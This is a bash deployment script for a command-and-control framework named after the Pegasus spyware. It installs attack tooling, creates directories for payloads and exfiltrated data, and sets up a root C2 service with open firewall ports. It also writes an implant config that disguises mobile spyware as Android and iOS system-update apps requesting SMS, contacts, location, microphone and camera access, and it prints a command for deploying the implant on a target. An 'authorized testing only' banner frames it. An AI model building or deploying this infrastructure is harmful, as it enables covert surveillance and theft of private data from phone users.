#!/bin/bash
#
# setup.sh — Pegasus-Class C2 Framework v2.0
# Full deployment script for authorized penetration testing
#

set -e

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════╗"
echo "║     Pegasus-Class C2 Framework v2.0 Setup        ║"
echo "║     Authorized Penetration Testing Only           ║"
echo "╚══════════════════════════════════════════════════╝"
echo -e "${NC}"

# Check running as root
if [ "$EUID" -ne 0 ]; then 
    echo -e "${YELLOW}[!] Some features require root. You may be prompted for sudo.${NC}"
fi

# Detect OS
OS="unknown"
if [ -f /etc/os-release ]; then
    . /etc/os-release
    OS=$ID
fi

echo -e "${GREEN}[*] Detected OS: $OS${NC}"

# Function to install packages
install_packages() {
    echo -e "${CYAN}[*] Installing system dependencies...${NC}"
    
    case $OS in
        kali|debian|ubuntu)
            sudo apt-get update
            sudo apt-get install -y \
                python3 python3-pip python3-venv \
                openssl ssl-cert \
                git curl wget \
                bluetooth bluez bluez-tools \
                libpcap-dev \
                net-tools iproute2 \
                dnsutils \
                aircrack-ng \
                apktool \
                zipalign \
                scrot \
                fswebcam \
                android-sdk-libsparse-utils \
                || true
            ;;
        *)
            echo -e "${YELLOW}[!] Unsupported OS. Installing minimal dependencies...${NC}"
            sudo apt-get install -y python3 python3-pip openssl || true
            ;;
    esac
}

# Setup Python virtual environment
setup_python() {
    echo -e "${CYAN}[*] Setting up Python virtual environment...${NC}"
    
    if [ ! -d "venv" ]; then
        python3 -m venv venv
    fi
    
    source venv/bin/activate
    
    echo -e "${CYAN}[*] Installing Python packages...${NC}"
    pip install --upgrade pip wheel setuptools
    
    pip install \
        aiohttp \
        aiohttp-cors \
        cryptography \
        pycryptodome \
        websockets \
        requests \
        dnspython \
        orjson \
        msgpack \
        colorama \
        rich \
        psutil \
        bcrypt \
        pillow \
        netifaces \
        scapy \
        protobuf \
        aiohttp-session \
        asyncio-dgram \
        aiohttp-socks \
        stem \
        python-dateutil \
        || true
    
    echo -e "${GREEN}[+] Python packages installed${NC}"
}

# Generate SSL certificates
generate_certs() {
    echo -e "${CYAN}[*] Generating SSL certificates...${NC}"
    
    mkdir -p certs
    
    if [ ! -f certs/cert.pem ] || [ ! -f certs/key.pem ]; then
        openssl req -x509 -newkey rsa:4096 -keyout certs/key.pem \
            -out certs/cert.pem -days 365 -nodes \
            -subj "/C=US/ST=California/L=San Francisco/O=Pegasus C2/CN=pegasus-c2.local"
        
        # Generate DH params for forward secrecy
        openssl dhparam -out certs/dhparam.pem 2048
        
        echo -e "${GREEN}[+] Certificates generated${NC}"
    else
        echo -e "${YELLOW}[!] Certificates exist, skipping${NC}"
    fi
}

# Create data directories
create_directories() {
    echo -e "${CYAN}[*] Creating data directories...${NC}"
    
    mkdir -p data
    mkdir -p data/payloads
    mkdir -p data/exfiltrated
    mkdir -p data/exploits
    mkdir -p web
    
    echo -e "${GREEN}[+] Directories created${NC}"
}

# Setup web interface files
setup_web() {
    echo -e "${CYAN}[*] Setting up web interface...${NC}"
    
    if [ ! -f web/dashboard.html ]; then
        echo -e "${YELLOW}[!] dashboard.html not found. Please copy it to web/ directory.${NC}"
    fi
    
    if [ ! -f web/terminal.html ]; then
        echo -e "${YELLOW}[!] terminal.html not found. Please copy it to web/ directory.${NC}"
    fi
}

# Build exploit payloads
build_payloads() {
    echo -e "${CYAN}[*] Building initial payload packages...${NC}"
    
    # Create initial payload config
    cat > data/payloads/pegasus_implant_config.json << 'PAYLOADEOF'
{
    "version": "2.0.0",
    "implants": {
        "android": {
            "package": "com.android.system.update",
            "permissions": [
                "INTERNET", "ACCESS_NETWORK_STATE", "READ_SMS",
                "READ_CONTACTS", "ACCESS_FINE_LOCATION", "RECORD_AUDIO",
                "CAMERA", "READ_EXTERNAL_STORAGE", "RECEIVE_BOOT_COMPLETED"
            ],
            "c2_protocol": "wss"
        },
        "ios": {
            "bundle_id": "com.apple.softwareupdated",
            "entitlements": [
                "com.apple.private.security.storage",
                "com.apple.private.mail"
            ],
            "c2_protocol": "wss"
        }
    },
    "c2": {
        "heartbeat": 30,
        "jitter_ms": 5000,
        "backoff_base": 60,
        "encryption": "X3DH+DoubleRatchet",
        "protocol": "WSS"
    }
}
PAYLOADEOF
    
    echo -e "${GREEN}[+] Payload config created${NC}"
}

# Setup persistence service
setup_service() {
    echo -e "${CYAN}[*] Setting up C2 as a system service (optional)...${NC}"
    
    if [ -d /etc/systemd/system ]; then
        cat > /tmp/pegasus-c2.service << 'SERVICEEOF'
[Unit]
Description=Pegasus C2 Server v2.0
After=network.target

[Service]
Type=simple
User=root
WorkingDirectory=/opt/pegasus-c2
ExecStart=/opt/pegasus-c2/venv/bin/python c2_server.py --host 0.0.0.0 --ws-port 8443 --http-port 8080
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
SERVICEEOF
        
        echo -e "${YELLOW}[!] To install service: sudo cp /tmp/pegasus-c2.service /etc/systemd/system/ && sudo systemctl enable pegasus-c2${NC}"
    fi
}

# Create firewall rules
setup_firewall() {
    echo -e "${CYAN}[*] Setting up firewall rules...${NC}"
    
    if command -v ufw &> /dev/null; then
        sudo ufw allow 8080/tcp  # HTTP dashboard
        sudo ufw allow 8443/tcp  # WSS C2
        echo -e "${GREEN}[+] Firewall rules added${NC}"
    elif command -v iptables &> /dev/null; then
        sudo iptables -A INPUT -p tcp --dport 8080 -j ACCEPT
        sudo iptables -A INPUT -p tcp --dport 8443 -j ACCEPT
        echo -e "${GREEN}[+] iptables rules added${NC}"
    fi
}

# Print summary
print_summary() {
    echo ""
    echo -e "${CYAN}╔══════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║              Setup Complete!                     ║${NC}"
    echo -e "${CYAN}╚══════════════════════════════════════════════════╝${NC}"
    echo ""
    echo -e "${GREEN}[*] To start the C2 server:${NC}"
    echo "    source venv/bin/activate"
    echo "    python3 c2_server.py --host 0.0.0.0 --ws-port 8443 --http-port 8080"
    echo ""
    echo -e "${GREEN}[*] Dashboard URL:${NC}"
    echo "    http://<server-ip>:8080/"
    echo ""
    echo -e "${GREEN}[*] Admin CLI:${NC}"
    echo "    python3 admin_cli.py --host <server-ip> --port 8443"
    echo ""
    echo -e "${GREEN}[*] Deploy implant on target:${NC}"
    echo "    python3 c2_client_implant.py --host <server-ip> --port 8443"
    echo ""
    echo -e "${YELLOW}[!] IMPORTANT: This framework is for authorized testing only${NC}"
    echo -e "${YELLOW}[!] Ensure you have explicit permission before deploying${NC}"
}

# Main
main() {
    install_packages
    setup_python
    generate_certs
    create_directories
    setup_web
    build_payloads
    setup_service
    setup_firewall
    print_summary
}

main "$@"
    